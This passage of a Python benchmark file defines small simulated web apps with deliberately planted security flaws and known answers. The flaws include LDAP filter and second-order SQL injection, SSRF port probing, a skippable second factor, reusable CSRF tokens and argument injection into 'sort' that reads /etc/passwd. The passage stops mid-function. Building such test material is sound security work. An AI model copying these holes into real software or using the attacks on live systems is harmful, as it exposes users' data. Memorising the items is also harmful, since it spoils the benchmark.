"""
A fifth set of claims with a known answer, for the proof benchmark
(`app.bench.proofing`).

It was written without looking at how the gate decides and without running
it. Many claims come in two kinds that look alike from the proof alone: the
same request, the same answer, and a different truth behind it. What is
true can always be found out by asking the application something more.
"""

import asyncio
import csv
import hashlib
import io
import json
import re
import sqlite3

from email import message_from_string
from email.utils import getaddresses
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import quote, urlsplit

from aiohttp import web

from app.bench.proof_cases import get, page, proof, slower, status, word
from app.bench.proof_cases_independent import CALLBACK, escaped, fields_of, form, mark, noisy, post
from app.bench.proof_cases_second import bearer
from app.bench.proofing import Outside, ProofCase
from app.bench.serving import BODY_TEXT, Handler, Served


PEOPLE = {
    '7': {'name': 'Ann Moss', 'email': 'ann@shop.test', 'phone': '+995 555 010 107', 'address': '4 Garden Lane'},
    '8': {'name': 'Ben Kerr', 'email': 'ben@shop.test', 'phone': '+995 555 010 108', 'address': '19 Mill Road'},
}

ACCOUNTS = '-- customers\nCREATE TABLE customers (id INTEGER, email TEXT, phone TEXT, password TEXT);\n'

YAML = {'Content-Type': 'application/yaml'}

FOREIGN = {'Origin': 'https://attacker.test'}

SCRIPT = '<!doctype html><title>Note</title><script>alert(4182)</script>'


def visitor(request: web.Request) -> Optional[str]:
    return request.cookies.get('session')


def person(who: str) -> Dict[str, str]:
    return PEOPLE.get(who, {'name': f'Customer {who}', 'email': f'customer{who}@shop.test', 'phone': '', 'address': ''})


def reply(served: Served, data: Dict[str, Any], code: int = 200) -> web.Response:
    return web.json_response({**data, 'request': mark(served)}, status=code)


def unknown(served: Served) -> web.Response:
    return reply(served, {'error': 'not found'}, 404)


def other_method(served: Served) -> web.Response:
    return reply(served, {'error': 'method not allowed'}, 405)


def sign_in_first(served: Served) -> web.Response:
    return reply(served, {'error': 'sign in first'}, 401)


def front(served: Served, title: str, *links: str) -> web.Response:
    return noisy(served, f'<h1>{title}</h1><ul>{"".join(f"<li><a href={chr(34)}{link}{chr(34)}>{link}</a></li>" for link in links)}</ul>')


def path_of(request: web.Request) -> List[str]:
    return [part for part in request.path.split('/') if part]


def reads(request: web.Request) -> bool:
    return request.method in ('GET', 'HEAD')


def filter_holds(text: str, entry: Dict[str, str]) -> bool:
    """
    Whether an entry matches a directory filter; a filter that cannot be
    read raises.
    """

    def node(at: int) -> Tuple[bool, int]:
        if text[at:at + 1] != '(':
            raise ValueError('bad filter')

        sign = text[at + 1:at + 2]

        if sign and sign in '&|!':
            held: List[bool] = []
            at += 2

            while text[at:at + 1] == '(':
                result, at = node(at)
                held.append(result)

            if text[at:at + 1] != ')' or not held:
                raise ValueError('bad filter')

            return all(held) if sign == '&' else any(held) if sign == '|' else not held[0], at + 1

        end = text.find(')', at)
        name, equals, value = text[at + 1:end].partition('=')

        if end < 0 or not equals or not name or '(' in text[at + 1:end]:
            raise ValueError('bad filter')

        pattern = '.*'.join(re.escape(part) for part in re.sub(r'\*+', '*', value).split('*'))
        name = name.lower()

        return name in entry and re.fullmatch(pattern, entry[name], re.IGNORECASE) is not None, end + 1

    result, end = node(0)

    if end != len(text):
        raise ValueError('bad filter')

    return result


def reception(_outside: Outside) -> Handler:
    """
    Tells a courier whether a colleague is in today. The name goes into
    the filter of the directory as it comes.
    """

    entries = [
        {'objectclass': 'person', 'uid': 'ben.k', 'cn': 'Ben Kerr', 'pin': '4182', 'present': 'yes'},
        {'objectclass': 'person', 'uid': 'eva.r', 'cn': 'Eva Rusk', 'pin': '7350', 'present': 'yes'},
        {'objectclass': 'person', 'uid': 'tom.l', 'cn': 'Tom Lind', 'pin': '2961', 'present': 'no'},
    ]

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'Reception', '/present?user=eva.r')

        if request.path != '/present':
            return noisy(served, '<h1>Page not found</h1>', 404)

        user = request.query.get('user', '')[:120]

        if not user:
            return noisy(served, '<p>Whom are you looking for?</p>', 400)

        try:
            found = [entry for entry in entries if filter_holds(f'(&(objectClass=person)(uid={user}))', entry)]

        except ValueError:
            return noisy(served, '<p>The directory could not be asked: bad search filter</p>', 500)

        if not found:
            return noisy(served, '<p>There is no colleague of this name.</p>')

        return noisy(served, '<p>Your colleague is in the house today.</p>' if found[0]['present'] == 'yes' else '<p>Your colleague is out today.</p>')

    return answer


def database_copy(_outside: Outside) -> Handler:
    """
    A copy of the customer table was left in a public folder.
    """

    rows = ''.join(f"INSERT INTO customers VALUES ({number},'{data['email']}','{data['phone']}','pbkdf2${hashlib.sha256(number.encode()).hexdigest()[:40]}');\n" for number, data in PEOPLE.items())

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if request.path == '/':
            return front(served, 'Garden shop', '/account', '/contact')

        if request.path == '/contact':
            return noisy(served, '<h1>Contact</h1><p>office@shop.test</p>')

        if request.path == '/files/customers.sql':
            return web.Response(text=ACCOUNTS + rows, content_type='application/sql')

        if request.path == '/account':
            return noisy(served, 'Sign in', 401) if who is None else noisy(served, f'<h1>{person(who)["name"]}</h1><p>{person(who)["email"]}</p><p>{person(who)["phone"]}</p>')

        return noisy(served, '<h1>Page not found</h1>', 404)

    return answer


def import_sample(_outside: Outside) -> Handler:
    """
    The page for developers offers a file with invented customers to try
    the import with. The customers of the shop are others.
    """

    rows = ''.join(f"INSERT INTO customers VALUES ({number},'{name}@example.org','+1 202 555 01{number}','pbkdf2${hashlib.sha256(name.encode()).hexdigest()[:40]}');\n" for number, name in ((11, 'mia.stone'), (12, 'leo.hart'), (13, 'ida.wells')))

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if request.path == '/':
            return front(served, 'Garden shop', '/account', '/developers')

        if request.path == '/developers':
            return noisy(served, '<h1>For developers</h1><p>Try the import with our <a href="/files/customers.sql">sample file</a>. The three customers in it are invented.</p>')

        if request.path == '/files/customers.sql':
            return web.Response(text=ACCOUNTS + rows, content_type='application/sql')

        if request.path == '/account':
            return noisy(served, 'Sign in', 401) if who is None else noisy(served, f'<h1>{person(who)["name"]}</h1><p>Customer number {escaped(who)}</p><p>{escaped(person(who)["email"])}</p>')

        return noisy(served, '<h1>Page not found</h1>', 404)

    return answer


def slow_sign_in(staff_only: bool) -> Any:
    """
    A sign-in with one text for every refusal. Either the password is
    hashed for known addresses only, or every address of the company,
    known or not, is looked up in the directory of the company first.
    """

    known = {'ann@shop.test': 'example-only', 'ben@shop.test': 'example-too', 'eva@mail.test': 'example-three'}
    pauses = [0.03, 0.09, 0.05, 0.02]

    def build(_outside: Outside) -> Handler:
        async def answer(served: Served, request: web.Request) -> web.Response:
            await asyncio.sleep(pauses[served.count() % len(pauses)])

            if request.path == '/':
                return front(served, 'Garden shop', '/api/login')

            if request.path != '/api/login':
                return unknown(served)

            if request.method != 'POST':
                return other_method(served)

            fields = fields_of(request)
            email, password = str(fields.get('email', '')).lower(), str(fields.get('password', ''))

            if '@' not in email or not password:
                return reply(served, {'error': 'email and password are needed'}, 422)

            if email.endswith('@shop.test') if staff_only else email in known:
                await asyncio.sleep(0.55)

            if known.get(email) == password:
                return reply(served, {'state': 'signed in'})

            return reply(served, {'error': 'wrong address or password'}, 401)

        return answer

    return build


def member_pages(_outside: Outside) -> Handler:
    """
    Members have a public page with a link to their website. Markup is
    escaped; the kind of address is not looked at.
    """

    sites = {'7': 'https://ann.test/', '8': 'https://ben.test/'}

    def answer(served: Served, request: web.Request) -> web.Response:
        parts, who = path_of(request), visitor(request)

        if not parts:
            return front(served, 'Members', '/people/7', '/people/8', '/profile')

        if parts[0] == 'people' and len(parts) == 2 and parts[1] in sites:
            return noisy(served, f'<h1>{escaped(person(parts[1])["name"])}</h1><p><a href="{escaped(sites[parts[1]])}">Website</a></p>')

        if parts != ['profile']:
            return noisy(served, '<h1>Page not found</h1>', 404)

        if who is None:
            return noisy(served, 'Sign in', 401)

        if request.method == 'POST':
            site = form(request).get('website', '')

            if not site or len(site) > 300:
                return noisy(served, '<p>Please enter the address of your website</p>', 422)

            sites[who] = site

        return noisy(served, f'<form method="post"><input name="website" value="{escaped(sites.get(who, ""))}"><button>Save</button></form>')

    return answer


def ticket_export(_outside: Outside) -> Handler:
    """
    Tickets can be exported for a spreadsheet. A cell that begins like a
    formula gets an apostrophe in front, which makes it text.
    """

    tickets: Dict[str, Tuple[str, str]] = {'500': ('7', 'Where is my chair?')}

    def cell(text: str) -> str:
        return f"'{text}" if text[:1] in ('=', '+', '-', '@', '\t', '\r') else text

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if who is None:
            return sign_in_first(served)

        if request.path == '/api/tickets' and request.method == 'POST':
            subject = str(fields_of(request).get('subject', ''))[:300]

            if not subject:
                return reply(served, {'error': 'a subject is needed'}, 422)

            number = str(501 + served.count())
            tickets[number] = (who, subject)

            return reply(served, {'ticket': number}, 201)

        if not reads(request):
            return other_method(served)

        if request.path == '/api/tickets':
            return reply(served, {'tickets': [{'ticket': number, 'subject': subject} for number, (owner, subject) in tickets.items() if owner == who]})

        if request.path != '/api/tickets/export.csv':
            return unknown(served)

        chosen = request.query.get('ticket')
        rows = [(number, cell(subject)) for number, (owner, subject) in tickets.items() if owner == who and chosen in (None, number)]
        sheet = io.StringIO()
        csv.writer(sheet).writerows([('ticket', 'subject'), *rows])

        return web.Response(text=sheet.getvalue(), content_type='text/csv')

    return answer


def feed_address(request: web.Request) -> Optional[Tuple[str, int]]:
    try:
        address = urlsplit(str(fields_of(request).get('url', '')))
        port = address.port

    except ValueError:
        return None

    if address.scheme not in ('http', 'https') or not address.hostname:
        return None

    return address.hostname, port or (443 if address.scheme == 'https' else 80)


def feed_reader(_outside: Outside) -> Handler:
    """
    Loads a feed from wherever it is told and says what went wrong,
    inside its own network as well.
    """

    listening = {22: 'SSH-2.0-OpenSSH_9.6', 6379: "-ERR unknown command 'GET'", 9100: '# HELP node_load1 1m load'}

    async def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'News reader', '/api/feeds')

        if request.path != '/api/feeds':
            return unknown(served)

        if request.method != 'POST':
            return reply(served, {'feeds': ['https://blog.example.test/feed.xml']}) if reads(request) else other_method(served)

        address = feed_address(request)

        if address is None:
            return reply(served, {'error': 'this is not an address of a feed'}, 422)

        if address == ('blog.example.test', 443):
            return reply(served, {'state': 'added', 'entries': 12}, 201)

        host, port = address

        if host not in ('127.0.0.1', 'localhost'):
            return reply(served, {'error': f'{host}: host not found'}, 422)

        if port not in listening:
            return reply(served, {'error': f'{host}:{port}: connection refused'}, 422)

        return reply(served, {'error': f'{host}:{port}: not a feed, the answer begins with {listening[port][:20]}'}, 422)

    return answer


def careful_reader(_outside: Outside) -> Handler:
    """
    Turns away the ports that never carry web pages, by a fixed list and
    before anything is connected, whatever the host is.
    """

    others = {21, 22, 23, 25, 53, 110, 143, 389, 465, 587, 993, 995, 6000, 6379, 6667}

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'News reader', '/api/feeds')

        if request.path != '/api/feeds':
            return unknown(served)

        if request.method != 'POST':
            return reply(served, {'feeds': ['https://blog.example.test/feed.xml']}) if reads(request) else other_method(served)

        address = feed_address(request)

        if address is None:
            return reply(served, {'error': 'this is not an address of a feed'}, 422)

        host, port = address

        if port in others:
            return reply(served, {'error': f'{host}:{port}: another protocol is spoken on this port'}, 422)

        if address == ('blog.example.test', 443):
            return reply(served, {'state': 'added', 'entries': 12}, 201)

        return reply(served, {'error': f'{host}:{port}: could not be reached'}, 422)

    return answer


def news_site(keeps_all: bool) -> Any:
    """
    News behind a cache. A method in a header that the site cannot handle
    gives an error. Either the cache keeps that error for everybody, or it
    leaves such requests alone, and one old article is simply broken.
    """

    articles = {'spring': 'New benches for the spring', 'harvest': 'Baskets for the harvest', 'winter-sale': 'Everything for less'}

    def build(_outside: Outside) -> Handler:
        kept: Dict[str, Tuple[int, str]] = {}

        def made(name: str, method: str) -> Tuple[int, str]:
            if method != 'GET' or (name == 'winter-sale' and not keeps_all):
                return 500, '<h1>Something went wrong</h1><p>Please try again later</p>'

            return 200, f'<h1>{articles[name]}</h1><p>Read more in our shop</p>'

        def answer(served: Served, request: web.Request) -> web.Response:
            parts = path_of(request)

            if not parts:
                return front(served, 'News', *(f'/news/{name}' for name in articles))

            if not reads(request):
                return page('<h1>Method not allowed</h1>', 405, X_Cache='BYPASS')

            if len(parts) != 2 or parts[0] != 'news' or parts[1] not in articles:
                return page('<h1>Page not found</h1>', 404, X_Cache='BYPASS')

            method = request.headers.get('X-HTTP-Method-Override', 'GET').upper()

            if method != 'GET' and not keeps_all:
                code, text = made(parts[1], method)

                return page(text, code, X_Cache='BYPASS', X_Request_Id=mark(served))

            hit = request.path_qs in kept
            code, text = kept.setdefault(request.path_qs, made(parts[1], method))

            return page(text, code, X_Cache='HIT' if hit else 'MISS', X_Request_Id=mark(served))

        return answer

    return build


def settings_form(_outside: Outside) -> Handler:
    """
    The form has a token, and any token that was ever given out will do.
    """

    given: Set[str] = set()
    emails: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if request.path == '/':
            return front(served, 'Garden shop', '/settings')

        if request.path != '/settings':
            return noisy(served, '<h1>Page not found</h1>', 404)

        if who is None:
            return noisy(served, 'Sign in', 401)

        notice = ''

        if request.method == 'POST':
            fields = form(request)

            if fields.get('token') not in given:
                return noisy(served, '<p>This form is too old. Please load it again.</p>', 403)

            if '@' not in fields.get('email', ''):
                return noisy(served, '<p>This is not an address</p>', 422)

            emails[who] = fields['email'][:100]
            notice = '<p class="notice">Your settings are saved</p>'

        token = hashlib.sha256(f'token-{who}-{served.count()}'.encode()).hexdigest()[:32]
        given.add(token)

        return noisy(served, f'{notice}<form method="post"><input type="hidden" name="token" value="{token}"><input name="email" value="{escaped(emails.get(who, person(who)["email"]))}"><button>Save</button></form>')

    return answer


def two_baskets(_outside: Outside) -> Handler:
    """
    A request that comes from another site is treated as one of a stranger,
    who gets a basket of their own.
    """

    prices = {'chair': 90, 'lamp': 40, 'vase': 15}
    baskets: Dict[str, List[str]] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        who, origin = visitor(request), request.headers.get('Origin')

        if request.path == '/':
            return front(served, 'Garden shop', '/basket')

        if request.path != '/basket':
            return unknown(served)

        foreign = origin is not None and urlsplit(origin).netloc != request.host
        key = request.query.get('id', '') if 'id' in request.query and request.query['id'].startswith('guest-') else f'customer-{who}'

        if reads(request):
            items = baskets.get(key, [])

            return reply(served, {'items': items, 'total': sum(prices[item] for item in items)})

        if request.method != 'POST':
            return other_method(served)

        item = form(request).get('item', '')

        if item not in prices:
            return reply(served, {'error': 'there is no such item'}, 422)

        if foreign or who is None:
            key = f'guest-{mark(served)}'

        baskets.setdefault(key, []).append(item)
        del baskets[key][:-20]

        return reply(served, {'basket': key, 'items': baskets[key], 'total': sum(prices[one] for one in baskets[key])})

    return answer


def foreign_money(converts: bool) -> Any:
    """
    An order can be paid in several currencies. The amount is compared with
    the total as a number; it is either taken for euro and converted for
    the card, or charged as it is in whatever currency was named.
    """

    rates = {'EUR': 1, 'USD': 1.1, 'GEL': 3, 'IDR': 17600}
    items = {'chair': 90, 'lamp': 40}

    def build(_outside: Outside) -> Handler:
        orders: Dict[str, Dict[str, Any]] = {}

        def answer(served: Served, request: web.Request) -> web.Response:
            parts, who, fields = path_of(request), visitor(request), fields_of(request)

            if not parts:
                return front(served, 'Garden shop', '/api/rates', '/api/orders', '/api/payments', '/help/payments')

            if parts == ['api', 'rates']:
                return reply(served, {'one_euro_is': rates})

            if parts == ['help', 'payments']:
                text = 'Amounts are in euro. The currency is the one your card is charged in, at the rate of the day.' if converts else 'You can pay in euro, dollar, lari and rupiah.'

                return noisy(served, f'<h1>Paying</h1><p>{text}</p>')

            if who is None:
                return sign_in_first(served)

            own = {number: order for number, order in orders.items() if order['owner'] == who}

            if parts == ['api', 'payments']:
                return reply(served, {'card_charges': [{'order': number, **order['charge']} for number, order in own.items() if order['charge']]})

            if parts == ['api', 'orders'] and request.method == 'POST':
                item = str(fields.get('item', ''))

                if item not in items:
                    return reply(served, {'error': 'there is no such item'}, 422)

                number = str(9000 + served.count())
                orders[number] = {'owner': who, 'item': item, 'total': items[item], 'charge': None}

                return reply(served, {'order': number, 'total': items[item], 'currency': 'EUR', 'state': 'open'}, 201)

            if parts == ['api', 'orders']:
                return reply(served, {'orders': list(own)})

            if parts[:2] != ['api', 'orders'] or len(parts) > 4 or parts[2] not in own:
                return unknown(served)

            order = own[parts[2]]

            if len(parts) == 3:
                return reply(served, {'order': parts[2], 'item': order['item'], 'total': order['total'], 'currency': 'EUR', 'state': 'paid' if order['charge'] else 'open'})

            if parts[3] != 'pay':
                return unknown(served)

            if request.method != 'POST':
                return other_method(served)

            amount, currency = fields.get('amount'), str(fields.get('currency', 'EUR'))

            if currency not in rates or isinstance(amount, bool) or not isinstance(amount, (int, float)):
                return reply(served, {'error': 'an amount and a currency we know are needed'}, 422)

            if not order['charge']:
                if amount != order['total']:
                    return reply(served, {'error': 'the amount is not the total of the order'}, 402)

                order['charge'] = {'amount': round(amount * rates[currency], 2) if converts else amount, 'currency': currency}

            return reply(served, {'order': parts[2], 'state': 'paid'})

        return answer

    return build


def second_factor(_outside: Outside) -> Handler:
    """
    The password gives a token that waits for the code from the telephone.
    The account does not ask whether the code ever came.
    """

    tokens: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        fields, token = fields_of(request), bearer(request)

        if request.path == '/':
            return front(served, 'Garden shop', '/api/login', '/api/code', '/api/account', '/api/session')

        if request.path == '/api/login':
            if request.method != 'POST':
                return other_method(served)

            if fields.get('email') != 'ann@shop.test' or fields.get('password') != 'example-only':
                return reply(served, {'error': 'wrong address or password'}, 401)

            token = hashlib.sha256(f'pending-{served.count()}'.encode()).hexdigest()[:40]
            tokens[token] = 'pending'

            return reply(served, {'token': token, 'next': 'send the code from your telephone to /api/code'})

        if request.path not in ('/api/code', '/api/account', '/api/session'):
            return unknown(served)

        if token not in tokens:
            return sign_in_first(served)

        if request.path == '/api/code':
            if request.method != 'POST':
                return other_method(served)

            if str(fields.get('code')) != '730164':
                return reply(served, {'error': 'wrong code'}, 403)

            tokens[token] = 'done'

        if request.path == '/api/account':
            return reply(served, {**PEOPLE['7'], 'orders': [{'id': 7001, 'total': 90}]})

        return reply(served, {'second_factor': tokens[token]})

    return answer


def password_change(_outside: Outside) -> Handler:
    """
    A new password ends all sessions except the one it was set in.
    """

    sessions: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        who, token = visitor(request), bearer(request)

        if request.path == '/':
            return front(served, 'Garden shop', '/api/sessions', '/api/password', '/api/account')

        if request.path == '/api/sessions' and request.method == 'POST':
            if who is None:
                return sign_in_first(served)

            token = hashlib.sha256(f'session-{who}-{served.count()}'.encode()).hexdigest()[:40]
            sessions[token] = who

            return reply(served, {'token': token}, 201)

        if request.path not in ('/api/sessions', '/api/password', '/api/account'):
            return unknown(served)

        if token not in sessions:
            return reply(served, {'error': 'this session has ended or never was'}, 401)

        owner = sessions[token]

        if request.path == '/api/account':
            return reply(served, dict(person(owner)))

        if request.path == '/api/sessions':
            return reply(served, {'open_sessions': sum(1 for one in sessions.values() if one == owner)})

        if request.method != 'POST':
            return other_method(served)

        if len(str(fields_of(request).get('new', ''))) < 8:
            return reply(served, {'error': 'the new password is too short'}, 422)

        for other in [one for one, name in sessions.items() if name == owner and one != token]:
            del sessions[other]

        return reply(served, {'state': 'password changed'})

    return answer


def numbered_visits(_outside: Outside) -> Handler:
    """
    A visit has its number in the address. Signing in keeps the number.
    """

    visits: Dict[str, Optional[str]] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        visit = request.query.get('visit', '')

        if request.path == '/':
            return front(served, 'Garden shop', '/start', '/login', '/account')

        if request.path == '/start':
            visit = hashlib.sha256(f'visit-{served.count()}'.encode()).hexdigest()[:24]
            visits[visit] = None

            return noisy(served, f'<h1>Welcome</h1><a href="/login?visit={visit}">Sign in</a>')

        if request.path not in ('/login', '/account'):
            return noisy(served, '<h1>Page not found</h1>', 404)

        if visit not in visits:
            return noisy(served, '<p>This visit is over. <a href="/start">Begin again</a></p>', 403)

        if request.path == '/account':
            if visits[visit] is None:
                return noisy(served, '<p>Please sign in</p>', 401)

            return noisy(served, f'<h1>{PEOPLE["7"]["name"]}</h1><p>{PEOPLE["7"]["email"]}</p><p>{PEOPLE["7"]["address"]}</p>')

        if request.method != 'POST':
            return noisy(served, '<form method="post"><input name="email"><input name="password" type="password"><button>Sign in</button></form>')

        fields = form(request)

        if fields.get('email') != 'ann@shop.test' or fields.get('password') != 'example-only':
            return noisy(served, '<p>Wrong address or password</p>', 401)

        visits[visit] = '7'

        return noisy(served, f'<p>You are signed in. <a href="/account?visit={visit}">Your account</a></p>')

    return answer


def file_shelf(opens: bool) -> Any:
    """
    Customers put files on a shelf and share the address. A file goes out
    with the type its name asks for, either to be shown or, shut off from
    the site, only to be saved.
    """

    types = {'html': 'text/html', 'txt': 'text/plain', 'css': 'text/css', 'csv': 'text/csv'}

    def build(_outside: Outside) -> Handler:
        files: Dict[str, Tuple[str, str]] = {}

        def answer(served: Served, request: web.Request) -> web.Response:
            parts = path_of(request)

            if not parts:
                return front(served, 'File shelf', '/files')

            if parts[0] != 'files' or len(parts) > 3:
                return unknown(served)

            if len(parts) == 1 and request.method == 'POST':
                if visitor(request) is None:
                    return sign_in_first(served)

                fields = fields_of(request)
                name, content = str(fields.get('name', '')), str(fields.get('content', ''))[:20000]

                if not re.fullmatch(r'[\w-]{1,40}\.[a-z]{2,4}', name) or name.rpartition('.')[2] not in types:
                    return reply(served, {'error': f'the name must end in one of {", ".join(types)}'}, 422)

                files[f'/files/{mark(served)}/{name}'] = (types[name.rpartition('.')[2]], content)

                return reply(served, {'path': list(files)[-1]}, 201)

            if not reads(request):
                return other_method(served)

            if len(parts) == 1:
                return reply(served, {'types': list(types)})

            if request.path not in files:
                return unknown(served)

            kind, content = files[request.path]
            headers = {} if opens else {'Content-Disposition': 'attachment', 'X-Content-Type-Options': 'nosniff', 'Content-Security-Policy': 'sandbox'}

            return web.Response(text=content, content_type=kind, headers=headers)

        return answer

    return build


def closing_page(policy: bool) -> Any:
    """
    The account page is protected by the old header against being framed.
    The page that closes the account has either the newer rule or none.
    """

    def build(_outside: Outside) -> Handler:
        closing: Set[str] = set()

        def answer(served: Served, request: web.Request) -> web.Response:
            who = visitor(request)

            if request.path == '/':
                return front(served, 'Garden shop', '/account', '/account/close')

            if request.path not in ('/account', '/account/close'):
                return noisy(served, '<h1>Page not found</h1>', 404)

            if who is None:
                return noisy(served, 'Sign in', 401)

            if request.path == '/account':
                state = 'will be closed in 30 days' if who in closing else 'is open'

                return page(f'<h1>Your account</h1><p>It {state}.</p><form method="get"><input name="find"><button>Find an order</button></form><footer>{mark(served)}</footer>', X_Frame_Options='DENY')

            token = hashlib.sha256(f'close-{who}'.encode()).hexdigest()[:32]
            rules = {'Content_Security_Policy': "default-src 'self'; frame-ancestors 'none'"} if policy else {}

            if request.method == 'POST':
                if form(request).get('token') != token:
                    return page('<p>Please load the page again</p>', 403, **rules)

                closing.add(who)

                return page('<p>Your account will be closed in 30 days</p>', **rules)

            return page(f'<h1>Close your account</h1><form method="post"><input type="hidden" name="token" value="{token}"><button>Close my account now</button></form><footer>{mark(served)}</footer>', **rules)

        return answer

    return build


def market_offers(_outside: Outside) -> Handler:
    """
    Offers of a market place. The seller can be asked for along with the
    offer, and is also shown on the page every seller must have.
    """

    sellers = {'4': {'name': 'Lind Woodwork', 'email': 'tom@lind-woodwork.test', 'phone': '+995 322 010 440', 'address': '8 Harbour Street'}}

    def answer(served: Served, request: web.Request) -> web.Response:
        parts = path_of(request)

        if not parts:
            return front(served, 'Market', '/api/offers/31', '/sellers/4')

        if not reads(request):
            return other_method(served)

        if len(parts) == 2 and parts[0] == 'sellers' and parts[1] in sellers:
            seller = sellers[parts[1]]

            return noisy(served, f'<h1>{seller["name"]}</h1><p>Legal notice and contact</p><p>{seller["address"]}</p><p>{seller["phone"]}</p><p>{seller["email"]}</p>')

        if parts != ['api', 'offers', '31']:
            return unknown(served)

        expand = request.query.get('expand')

        if expand not in (None, '', 'seller'):
            return reply(served, {'error': f'{expand[:40]} cannot be expanded'}, 400)

        return reply(served, {'offer': 31, 'item': 'Oak bench', 'price': 210, 'seller': {'id': 4, **sellers['4']} if expand else 4})

    return answer


def talkative_error(_outside: Outside) -> Handler:
    """
    The error page is meant for developers and lists the latest requests,
    whoever sent them.
    """

    latest: List[str] = []

    def answer(served: Served, request: web.Request) -> web.Response:
        who, parts = visitor(request), path_of(request)
        latest.append(f'{request.method} {request.path_qs[:200]} by {"customer " + who if who else "a guest"}')
        del latest[:-10]

        if not parts:
            return front(served, 'Garden shop', '/orders/7001', '/reset')

        if parts == ['reset']:
            if not re.fullmatch(r'[\w-]{8,40}', request.query.get('code', '')):
                return noisy(served, '<p>This link is not complete</p>', 400)

            return noisy(served, '<h1>New password</h1><form method="post"><input name="password" type="password"><button>Save</button></form>')

        if parts[0] != 'orders' or len(parts) != 2:
            return noisy(served, '<h1>Page not found</h1>', 404)

        if not re.fullmatch(r'[0-9]{1,9}', parts[1]):
            lines = ''.join(f'<li>{escaped(line)}</li>' for line in reversed(latest))

            return noisy(served, f'<h1>ValueError</h1><pre>orders.py, line 31: number = int(value)</pre><h2>Latest requests</h2><ol>{lines}</ol>', 500)

        if who is None:
            return noisy(served, 'Sign in', 401)

        return noisy(served, '<h1>Order 7001</h1><p>One chair, 90 EUR</p>') if (who, parts[1]) == ('7', '7001') else noisy(served, '<p>There is no such order</p>', 404)

    return answer


def saved_filters(_outside: Outside) -> Handler:
    """
    Saving a filter is done with bound values. Using it puts the saved
    text into the query.
    """

    database = sqlite3.connect(':memory:', check_same_thread=False)
    database.executescript('''
        CREATE TABLE filters (id INTEGER PRIMARY KEY, owner TEXT, colour TEXT);
        CREATE TABLE orders (id INTEGER, owner TEXT, colour TEXT, send_to TEXT);
        INSERT INTO orders VALUES (7001, '7', 'green', '4 Garden Lane'), (7002, '7', 'black', '4 Garden Lane'), (8001, '8', 'white', '19 Mill Road');
    ''')

    def answer(served: Served, request: web.Request) -> web.Response:
        parts, who = path_of(request), visitor(request)

        if not parts:
            return front(served, 'Garden shop', '/api/filters')

        if parts[:2] != ['api', 'filters'] or len(parts) not in (2, 4):
            return unknown(served)

        if who is None:
            return sign_in_first(served)

        if len(parts) == 2 and request.method == 'POST':
            colour = str(fields_of(request).get('colour', ''))[:200]

            if not colour:
                return reply(served, {'error': 'a colour is needed'}, 422)

            number = database.execute('INSERT INTO filters (owner, colour) VALUES (?, ?)', (who, colour)).lastrowid

            return reply(served, {'filter': number, 'colour': colour}, 201)

        if not reads(request):
            return other_method(served)

        if len(parts) == 2:
            return reply(served, {'filters': [{'filter': row[0], 'colour': row[1]} for row in database.execute('SELECT id, colour FROM filters WHERE owner = ?', (who,))]})

        found = database.execute('SELECT colour FROM filters WHERE id = ? AND owner = ?', (parts[2], who)).fetchone()

        if parts[3] != 'orders' or found is None:
            return unknown(served)

        try:
            rows = database.execute(f"SELECT id, colour, send_to FROM orders WHERE owner = ? AND colour = '{found[0]}'", (who,)).fetchall()

        except (sqlite3.Error, sqlite3.Warning):
            return reply(served, {'error': 'the filter cannot be used'}, 500)

        return reply(served, {'orders': [dict(zip(('id', 'colour', 'send_to'), row)) for row in rows]})

    return answer


def spare_parts(_outside: Outside) -> Handler:
    """
    A search with LIKE and a bound value. The signs that stand for any
    letter keep their meaning; the list is public anyway.
    """

    database = sqlite3.connect(':memory:', check_same_thread=False)
    database.executescript('''
        CREATE TABLE parts (id INTEGER, name TEXT, price INTEGER);
        INSERT INTO parts VALUES (1, 'Bolt', 1), (2, 'Hinge', 4), (3, 'Hose', 12), (4, 'Pump', 80), (5, 'Valve', 9), (6, 'Wheel', 25);
    ''')

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'Spare parts', '/parts', '/api/parts?name=ho')

        if not reads(request):
            return other_method(served)

        if request.path == '/parts':
            rows = database.execute('SELECT name, price FROM parts').fetchall()

            return noisy(served, f'<h1>All spare parts</h1><ul>{"".join(f"<li>{name}, {price} EUR</li>" for name, price in rows)}</ul>')

        if request.path != '/api/parts':
            return unknown(served)

        name = request.query.get('name', '')[:100]

        if not name:
            return reply(served, {'error': 'name is needed'}, 400)

        rows = database.execute('SELECT id, name, price FROM parts WHERE name LIKE ?', (f'{name}%',)).fetchall()

        return reply(served, {'count': len(rows), 'parts': [dict(zip(('id', 'name', 'price'), row)) for row in rows]})

    return answer


def sorted_lists(_outside: Outside) -> Handler:
    """
    Runs `sort` with the name of a list as its argument, without a shell.
    A name that begins with a dash is an option for the program.
    """

    lists = {'colours.txt': 'white\ngreen\nblack\n', 'towns.txt': 'Poti\nBatumi\nGori\n'}
    system = {'/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nshop:x:1000:1000::/srv/shop:/usr/sbin/nologin', '/etc/hostname': 'shop-web-2'}

    def output(name: str) -> Tuple[int, str]:
        if name == '--version':
            return 200, 'sort (GNU coreutils) 9.4\n'

        if name == '--help':
            return 200, 'Usage: sort [OPTION]... [FILE]...\n  or:  sort [OPTION]... --files0-from=F\n'

        if name.startswith('--files0-from='):
            source = name.partition('=')[2]

            if source not in system:
                return 500, f"sort: cannot open '{source}' for reading: No such file or directory\n"

            return 500, f"sort: cannot read: '{system[source]}': No such file or directory\n"

        if name in ('-r', '-n', '-u', '-f', '-b'):
            return 200, ''

        if name.startswith('-'):
            return 500, f"sort: unrecognized option '{name}'\nTry 'sort --help' for more information.\n"

        if name not in lists:
